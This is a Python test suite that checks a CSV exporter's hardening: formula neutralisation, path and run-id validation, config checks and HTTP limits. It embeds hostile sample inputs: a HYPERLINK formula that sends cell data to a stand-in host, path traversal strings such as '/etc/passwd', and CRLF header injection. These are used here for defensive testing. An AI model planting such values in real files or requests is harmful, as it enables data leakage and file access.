"""Regression tests for the pre-release security review: CSV formula protection, publishing across file systems, unexpected
errors, run-id and manifest validation, resume checks, configuration validation and HTTP client limits."""
import csv
import errno
import io
import json
import os
import re
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from unittest import mock
from contextlib import redirect_stderr, redirect_stdout

from verified_export import config, engine, roundtrip, writer
from verified_export.__main__ import main
from verified_export.demo.data import TOWNS
from verified_export.demo.provider import DemoProvider
from verified_export.demo.server import serve
from verified_export.htmlparse import html_text
from verified_export.http import Forbidden, HttpClient, ResponseTooLarge
from verified_export.model import Column, Request, Row
from verified_export.provider import Provider, compile_allowlist
from verified_export.schema import JUNK
from verified_export.store import RunStore, StoreError

from .helpers import Case

FORMULAS = ['=HYPERLINK("http://example.com/?"&A1,"click")', "@SUM(1+1)", "+1+1", "-2+3", "\t=1", "\r=1", "=", "-", "+x",
            "'=1", "''@x", "'-a", "'", "-5", "+1.5", "-1,234.50", "plain", "", "a=b", " =1"]


class TestFormulaProtection(unittest.TestCase):
    def test_protect_prefixes_only_what_a_spreadsheet_could_run(self):
        self.assertEqual(writer.protect("=1+1"), "'=1+1")
        self.assertEqual(writer.protect("@SUM(1)"), "'@SUM(1)")
        self.assertEqual(writer.protect("-2+3"), "'-2+3")
        self.assertEqual(writer.protect("\t=1"), "'\t=1")
        for safe in ("plain", "", "a=b", "-5", "+1.5", "-1,234.50", " =1", "'x"):
            self.assertEqual(writer.protect(safe), safe, safe)

    def test_protect_and_unprotect_are_exact_inverses(self):
        for v in FORMULAS:
            self.assertEqual(roundtrip.unprotect(writer.protect(v)), v, repr(v))

    def write(self, folder, values, **kw):
        cols = [Column("v", "=Value"), Column("n", "N")]
        rows = [Row(str(i), {"v": v, "n": str(i)}) for i, v in enumerate(values)]
        sink = writer.StreamingCsv(folder / "x.csv", folder / "t.csv", cols, **kw)
        for i, r in enumerate(rows):
            sink.write(1, i, r)
        sink.close()
        return sink, cols, {1: type("P", (), {"rows": rows})}

    def test_written_cells_are_neutralised_and_the_round_trip_still_passes(self):
        with tempfile.TemporaryDirectory() as d:
            sink, cols, pages = self.write(Path(d), FORMULAS)
            with open(Path(d) / "x.csv", encoding="utf-8-sig", newline="") as f:
                rows = list(csv.reader(f))
            self.assertEqual(rows[0][0], "'=Value", "the header is protected too")
            number = re.compile(r"[+-]?\d[\d,]*(\.\d+)?")
            for (cell, _), original in zip(rows[1:], FORMULAS):
                runnable = cell[:1] in "=+-@\t\r" and cell != "" and not number.fullmatch(cell)
                self.assertFalse(runnable, f"{cell!r} could still run as a formula")
                self.assertEqual(roundtrip.unprotect(cell), original)
            self.assertEqual(roundtrip.check(Path(d) / "x.csv", writer.headers(cols), sink, cols, pages), ([], len(FORMULAS)))

    def test_a_value_changed_after_writing_is_still_caught_when_protected(self):
        with tempfile.TemporaryDirectory() as d:
            sink, cols, pages = self.write(Path(d), ["=1+1", "ok"])
            p = Path(d) / "x.csv"
            p.write_bytes(p.read_bytes().replace(b"'=1+1", b"=1+1"))      # protection stripped by a tampered file
            probs, _ = roundtrip.check(p, writer.headers(cols), sink, cols, pages)
            self.assertEqual(len(probs), 1, probs)
            self.assertIn("could run as a spreadsheet formula", probs[0])

    def test_csv_safe_can_be_turned_off_and_then_cells_are_verbatim(self):
        with tempfile.TemporaryDirectory() as d:
            sink, cols, pages = self.write(Path(d), ["=1+1"], csv_safe=False)
            self.assertIn(b",=1+1,", (Path(d) / "x.csv").read_bytes().replace(b"\r\n", b",") + b",")
            self.assertEqual(roundtrip.check(Path(d) / "x.csv", writer.headers(cols), sink, cols, pages), ([], 1))

    def test_the_run_index_protects_the_dataset_name(self):
        with tempfile.TemporaryDirectory() as d:
            p = writer.append_index(Path(d), {"dataset": '=HYPERLINK("http://example.com")', "run_id": "r"})
            with open(p, encoding="utf-8-sig", newline="") as f:
                row = list(csv.DictReader(f))[0]
            self.assertTrue(row["dataset"].startswith("'="), row["dataset"])


class FormulaProvider(DemoProvider):
    """The demo provider, but a hostile source: free-text cells that start like formulas."""

    def parse_page(self, html):
        pg = super().parse_page(html)
        for r in pg.rows:
            r.cells["address"] = '=HYPERLINK("http://example.com/?"&A1,"click")' if int(r.id) % 2 else "@SUM(1+1)"
        return pg


class TestEndToEndHardening(Case):
    def test_hostile_formulas_are_published_neutralised(self):
        _, url = self.server()
        out, _ = self.export(url, provider=FormulaProvider())
        self.assertEqual(out["status"], "PASS", out["summary"])
        with open(out["csv"], encoding="utf-8-sig", newline="") as f:
            addresses = [r["Registered address"] for r in csv.DictReader(f)]
        self.assertEqual(len(addresses), 230)
        self.assertTrue(all(a.startswith("'") for a in addresses), addresses[:2])
        self.assertNotIn("FAIL", {c["status"] for c in out["checks"]})

    def test_formulas_stay_verbatim_when_csv_safe_is_off(self):
        _, url = self.server()
        out, _ = self.export(url, provider=FormulaProvider(), csv_safe=False)
        self.assertEqual(out["status"], "PASS", out["summary"])
        with open(out["csv"], encoding="utf-8-sig", newline="") as f:
            self.assertTrue(next(csv.DictReader(f))["Registered address"].startswith(("=", "@")))

    def test_publishing_across_file_systems_copies_then_renames(self):
        _, url = self.server()
        real = os.replace

        def replace(src, dst):
            if Path(src).name == "export.csv.partial":      # only the rename out of the raw folder crosses file systems
                raise OSError(errno.EXDEV, "Invalid cross-device link")
            return real(src, dst)

        with mock.patch.object(engine.os, "replace", replace):
            out, _ = self.export(url)
        self.assertEqual(out["status"], "PASS", out["summary"])
        self.assertEqual(len(self.outputs()), 1)
        self.assertGreater(Path(out["csv"]).stat().st_size, 1000)
        self.assertEqual([p.name for p in (self.root / "output").glob(".*")], [], "a partial copy was left behind")
        self.assertEqual(list((self.root / "raw").glob("*/export.csv.partial")), [])

    def test_a_failed_publish_leaves_no_empty_csv_and_reports_failure(self):
        _, url = self.server()

        real = os.replace

        def replace(src, dst):
            if Path(src).name == "export.csv.partial":
                raise OSError(errno.ENOSPC, "No space left on device")
            return real(src, dst)

        with mock.patch.object(engine.os, "replace", replace):
            out, _ = self.export(url)
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))
        self.assertIn("No space left", out["reason"])
        self.assertEqual(self.outputs(), [], "an empty or partial CSV was left in the output folder")
        self.assertTrue(Path(out["report_json"]).exists())

    def test_a_provider_bug_is_a_clean_failure_not_a_traceback(self):
        class Broken(DemoProvider):
            def parse_page(self, html):
                raise KeyError("boom")

        _, url = self.server()
        out, _ = self.export(url, provider=Broken())
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))
        self.assertIn("KeyError", out["reason"])
        self.assertEqual(self.outputs(), [])

    def test_an_invalid_header_value_is_refused_not_a_traceback(self):
        class Bad(DemoProvider):
            def page_request(self, page):
                return Request("GET", f"/records?page={page}", headers={"Accept": "text/html\r\nX-Injected: 1"})

        _, url = self.server()
        out, ex = self.export(url, provider=Bad())
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))
        self.assertEqual([p for _, p in ex.client.sent if p.startswith("/records")], [], "the bad request must never be sent")

    def test_a_run_id_with_a_trailing_newline_is_refused(self):
        _, url = self.server()
        out, _ = self.export(url, resume="20260101-120000-abcd\n")
        self.assertEqual(out["status"], "FAILED")
        self.assertFalse((self.root / "raw").exists() and any((self.root / "raw").iterdir()))

    def test_resume_refuses_a_different_provider(self):
        _, url = self.server({"rate_limit_page": 3})
        paused, _ = self.export(url)
        self.assertEqual(paused["status"], "PAUSED")

        class Other(DemoProvider):
            name = "someone-else"

        out, ex = self.export(url, resume=paused["run_id"], provider=Other())
        self.assertEqual(out["status"], "FAILED")
        self.assertIn("different provider", out["reason"])
        self.assertEqual(ex.client.sent, [])

    def test_a_corrupt_state_file_is_a_clean_failure(self):
        _, url = self.server({"rate_limit_page": 3})
        paused, ex = self.export(url)
        (ex.store.dir / "state.json").write_text("{not json", encoding="utf-8")
        out, _ = self.export(url, resume=paused["run_id"])
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))

    def test_a_retry_after_on_503_pauses_instead_of_retrying(self):
        class Handler(BaseHTTPRequestHandler):
            hits = 0

            def do_GET(self):
                type(self).hits += 1
                self.send_response(503)
                self.send_header("Retry-After", "120")
                self.end_headers()

            def log_message(self, *a):
                pass

        srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (srv.shutdown(), srv.server_close()))
        out, _ = self.export(f"http://127.0.0.1:{srv.server_address[1]}")
        self.assertEqual((out["status"], out["exit_code"]), ("PAUSED", 3))
        self.assertEqual(Handler.hits, 1, "the first 503 with a Retry-After stops the run: no retry, nothing more sent")
        self.assertIn("Retry-After", out["reason"])


class TestStoreHardening(unittest.TestCase):
    def test_a_manifest_cannot_point_outside_the_run_folder(self):
        with tempfile.TemporaryDirectory() as d:
            s = RunStore(Path(d), "20260101-120000-abcd", create=True)
            outside = Path(d) / "secret.html"
            outside.write_bytes(b"not part of the run")
            for rel in ("../../secret.html", "/etc/passwd", "pages/../../secret.html", "pages/x.txt", None, 5):
                s.state["pages"]["1"] = {"file": rel, "sha256": "0" * 64}
                self.assertFalse(s.has_page(1), rel)
                with self.assertRaises(StoreError, msg=rel):
                    s.page_bytes(1)
            s.state["details"]["x"] = {"file": "../../secret.html"}
            with self.assertRaises(StoreError):
                s.detail_bytes("x")

    def test_run_id_must_match_completely(self):
        with tempfile.TemporaryDirectory() as d:
            for bad in ("20260101-120000-abcd\n", "../20260101-120000-abcd", "", "x", None):
                with self.assertRaises(StoreError, msg=repr(bad)):
                    RunStore(Path(d), bad, create=False)


class TestHtmlParseDepth(unittest.TestCase):
    def test_deeply_nested_markup_does_not_exhaust_the_recursion_limit(self):
        self.assertEqual(html_text("<div>" * 6000 + "deep" + "</div>" * 6000), "deep")

    def test_block_and_inline_text_is_unchanged(self):
        self.assertEqual(html_text("<div>a<p>b <b>c</b></p>d<script>x</script><ul><li>1<li>2</ul></div>"), "a\nb c\nd\n1\n2")


class TestConfigValidation(unittest.TestCase):
    def test_wrong_types_and_ranges_are_plain_errors(self):
        for bad in ({"min_delay_s": "1"}, {"max_delay_s": None, "min_delay_s": "x"}, {"timeout_s": float("nan")}, {"timeout_s": 0},
                    {"timeout_s": -1}, {"timeout_s": True}, {"max_retries": -1}, {"max_retries": 10**9}, {"max_retries": 1.5},
                    {"max_pages": -5}, {"max_pages": 0}, {"detail_sample": True}, {"detail_sample": -1}, {"detail_sample_max": -1},
                    {"label": 5}, {"label": "é"}, {"label": "a b"}, {"output_dir": ""}, {"raw_dir": 5}, {"seed": 1.5},
                    {"seed": True}, {"csv_safe": "yes"}, {"backoff_base_s": -1}, {"double_pass_auto_rows": -1}):
            with self.assertRaises(ValueError, msg=bad):
                config.load(None, bad, loopback=True)

    def test_backoff_has_a_floor_for_remote_hosts_and_defaults_are_valid(self):
        with self.assertRaises(ValueError):
            config.load(None, {"backoff_base_s": 0.1})
        self.assertTrue(config.load(None)["csv_safe"])
        self.assertEqual(config.load(None, {"seed": "abc"})["seed"], "abc")
        self.assertEqual(config.load(None, {"seed": 7})["seed"], 7)

    def test_a_config_file_that_is_not_utf8_is_a_plain_error(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "c.json"
            p.write_bytes(b"\xff\xfe\x00bad")
            with self.assertRaises(ValueError):
                config.load(p)


class _Big(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"x" * 5000)

    def log_message(self, *a):
        pass


class TestHttpLimits(unittest.TestCase):
    AL = compile_allowlist([("GET", r"/big$")])

    def test_an_oversized_response_is_refused(self):
        srv = ThreadingHTTPServer(("127.0.0.1", 0), _Big)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (srv.shutdown(), srv.server_close()))
        url = f"http://127.0.0.1:{srv.server_address[1]}"
        self.assertEqual(len(HttpClient(url, self.AL, max_bytes=5000).send(Request("GET", "/big")).body), 5000)
        with self.assertRaises(ResponseTooLarge):
            HttpClient(url, self.AL, max_bytes=4999).send(Request("GET", "/big"))

    def test_remote_hosts_need_https_and_urls_carry_no_credentials(self):
        HttpClient("https://data.example.com", self.AL)
        for ok in ("http://127.0.0.1:8000", "http://localhost:8000"):
            HttpClient(ok, self.AL)
        for bad in ("http://data.example.com", "https://" + "user" + ":" + "x" + "@data.example.com", "https://" + "user" + "@data.example.com",
                    "https://data.example.com/?x=1", "https://data.example.com/#x", "http://evil@127.0.0.1", "https://"):
            with self.assertRaises(ValueError, msg=bad):
                HttpClient(bad, self.AL)

    def test_the_host_header_cannot_be_replaced_and_values_are_checked(self):
        c = HttpClient("http://127.0.0.1:1", self.AL)
        for headers in ({"Host": "other.example.com"}, {"host": "x"}, {"X-A": "a\r\nb"}, {"X-A": "a\nb"}, {"X-A": "a\x00"}, {"X-A": 5}):
            with self.assertRaises(Forbidden, msg=headers):
                c.send(Request("GET", "/big", headers=headers))
        self.assertEqual(c.sent, [])
        HttpClient("http://127.0.0.1:1", self.AL, headers={"Accept": "text/html", "X-Tab": "a\tb"})


class TestDemoDataIsFictional(unittest.TestCase):
    def test_postcode_areas_do_not_exist(self):
        """No demo address can be real: every postcode area is one the Post Office has never used."""
        unused = {"KX", "WX", "NX", "SX", "TX", "MX"}
        for _, post in TOWNS:
            self.assertIn(post[:2], unused, post)


class TestSecondReview(Case):
    """Findings of the second independent review of the release candidate."""

    def test_an_unusable_output_folder_fails_before_any_request(self):
        (self.root / "output").write_text("a file where the folder should be", encoding="utf-8")
        _, url = self.server()
        out, ex = self.export(url)
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))
        self.assertIn("output folder", out["reason"])
        self.assertEqual(ex.client.sent, [], "nothing may be fetched when the result could not be written")
        self.assertFalse((self.root / "raw").exists())

    def test_a_report_that_cannot_be_written_does_not_raise(self):
        _, url = self.server()
        with mock.patch.object(engine.writer, "write_json", side_effect=OSError(errno.ENOSPC, "No space left on device")):
            out, _ = self.export(url)
        self.assertEqual(out["status"], "PASS")
        self.assertIn("could not be written", out["summary"])
        self.assertIsNone(out["report_json"])

    def test_resuming_a_remote_run_against_another_base_url_is_refused(self):
        _, url = self.server({"rate_limit_page": 3})
        paused, ex = self.export(url)
        state = ex.store.dir / "state.json"
        st = json.loads(state.read_text(encoding="utf-8"))
        st["base_url"] = "https://data.example.com"
        state.write_text(json.dumps(st), encoding="utf-8")
        out, ex2 = self.export(url, resume=paused["run_id"])
        self.assertEqual(out["status"], "FAILED")
        self.assertEqual(ex2.client.sent, [])

    def test_the_pacing_floor_is_enforced_by_the_exporter_itself(self):
        cfg = config.load(None, {"min_delay_s": 0.0, "max_delay_s": 0.0, "detail_delay_s": 0.0, "backoff_base_s": 0.0}, loopback=True)
        client = HttpClient("https://data.example.com", DemoProvider.allowlist)
        with self.assertRaises(ValueError):
            engine.Exporter(DemoProvider(), client, cfg, root=self.root)


class TestSecondReviewUnits(unittest.TestCase):
    def test_run_ids_accept_ascii_digits_only(self):
        with tempfile.TemporaryDirectory() as d:
            with self.assertRaises(StoreError):
                RunStore(Path(d), "\u0662\u0660\u0662\u0666\u0660\u0661\u0660\u0661-120000-abcd", create=True)
            self.assertEqual(list(Path(d).iterdir()), [])

    def test_cli_setup_problems_exit_2_not_1(self):
        with tempfile.TemporaryDirectory() as d, redirect_stderr(io.StringIO()):
            self.assertEqual(main(["export", "--base-url", "http://127.0.0.1:1", "--provider", "no.such.module:Cls"]), 2)
            self.assertEqual(main(["export", "--base-url", "http://127.0.0.1:1", "--provider", "verified_export.demo.provider:Nope"]), 2)
            self.assertEqual(main(["diff", str(Path(d) / "missing-a.csv"), str(Path(d) / "missing-b.csv")]), 2)
            p = Path(d) / "c.json"
            p.write_text('{"timeout_s": 1' + "0" * 400 + "}", encoding="utf-8")
            self.assertEqual(main(["export", "--base-url", "http://127.0.0.1:1", "--config", str(p)]), 2)

    def test_a_huge_integer_in_the_config_is_a_plain_error(self):
        with self.assertRaises(ValueError):
            config.load(None, {"timeout_s": 10**400}, loopback=True)
        with self.assertRaises(ValueError):
            config.load(None, {"double_pass": 1}, loopback=True)

    def test_hostile_markup_cannot_make_parsing_quadratic(self):
        t = time.perf_counter()
        html_text("<div>" * 20000 + "</x>" * 20000)
        self.assertLess(time.perf_counter() - t, 3.0)
        t = time.perf_counter()
        for _, rx in JUNK:
            rx.search("<a" * 80000)
        self.assertLess(time.perf_counter() - t, 3.0)

    def test_end_tags_still_close_the_nearest_open_element(self):
        self.assertEqual(html_text("<div>a<p>b</div>c</p>d"), "a\nb\ncd")
        self.assertEqual(html_text("<b>x</i>y</b>z"), "xyz")
        self.assertEqual(html_text("<p>one<p>two"), "one\ntwo")

    def test_a_console_that_cannot_show_a_character_does_not_break_logging(self):
        ascii_out = io.TextIOWrapper(io.BytesIO(), encoding="ascii", errors="strict")
        with mock.patch.object(sys, "stdout", ascii_out):
            engine._print("dataset \u00e9\u00e8 loaded")
            ascii_out.flush()
            self.assertIn(b"dataset ?? loaded", ascii_out.buffer.getvalue())

    def test_a_bad_port_is_a_configuration_error(self):
        for bad in ("http://127.0.0.1:abc", "https://data.example.com:99999999"):
            with self.assertRaises(ValueError, msg=bad):
                HttpClient(bad, compile_allowlist([("GET", r"/x$")]))


class TestThirdReview(Case):
    def test_a_lone_surrogate_from_a_hostile_source_does_not_escape_the_run(self):
        class Hostile(DemoProvider):
            def parse_page(self, html):
                pg = super().parse_page(html)
                pg.dataset_name = "bad\ud800name"
                return pg

        _, url = self.server()
        out, _ = self.export(url, provider=Hostile())
        self.assertIn(out["status"], ("PASS", "FAILED"))
        for f in (self.root / "output").glob("*.report.*"):
            self.assertGreater(f.stat().st_size, 0, f"{f.name} is empty")

    def test_a_pause_whose_progress_cannot_be_saved_is_a_clean_failure(self):
        real = engine.RunStore.save

        def save(self):
            if self.state.get("blocks"):
                raise OSError(errno.ENOSPC, "No space left on device")
            real(self)

        _, url = self.server({"rate_limit_page": 3})
        with mock.patch.object(engine.RunStore, "save", save):
            out, _ = self.export(url)
        self.assertEqual((out["status"], out["exit_code"]), ("FAILED", 2))
        self.assertIn("progress could not be saved", out["reason"])

    def test_a_run_started_on_this_machine_cannot_be_resumed_against_a_remote_host(self):
        _, url = self.server({"rate_limit_page": 3})
        paused, _ = self.export(url)
        client = HttpClient("https://data.example.com", DemoProvider.allowlist)
        ex = engine.Exporter(DemoProvider(), client, config.load(None, {"seed": "t"}), root=self.root, log=lambda *a: None,
                             sleep=lambda s: None)
        out = ex.run(resume=paused["run_id"])
        self.assertEqual(out["status"], "FAILED")
        self.assertEqual(client.sent, [])


class TestThirdReviewUnits(unittest.TestCase):
    def test_the_csv_hash_is_computed_in_pieces_and_is_correct(self):
        import hashlib
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "big.csv"
            p.write_bytes(os.urandom(2_500_000))
            self.assertEqual(engine._sha256_file(p), hashlib.sha256(p.read_bytes()).hexdigest())

    def test_every_way_a_provider_spec_can_fail_is_a_setup_problem(self):
        base = ["export", "--base-url", "http://127.0.0.1:1", "--provider"]
        with redirect_stderr(io.StringIO()):
            for spec in (":", "json:JSONDecoder", "json:nothing", "no.such:Cls", "verified_export.demo.provider:ID"):
                self.assertEqual(main(base + [spec]), 2, spec)
            with self.assertRaises(SystemExit) as cm:          # no "module:Class" at all
                main(base + ["x"])
            self.assertEqual(cm.exception.code, 2)

    def test_demo_arguments_are_validated(self):
        with redirect_stderr(io.StringIO()):
            self.assertEqual(main(["demo-server", "--port", "99999"]), 2)
            self.assertEqual(main(["demo", "--records", "100000000000000000000"]), 2)
            self.assertEqual(main(["demo", "--records", "0"]), 2)
            self.assertEqual(main(["demo", "--records", "-5"]), 2)

    def test_report_files_replace_lone_surrogates_instead_of_failing(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "r.json"
            writer.write_json(p, {"name": "a\ud800b"})
            self.assertIn("\\ud800", p.read_text(encoding="utf-8"))
            writer.append_index(Path(d), {"dataset": "a\ud800b"})


if __name__ == "__main__":
    unittest.main()
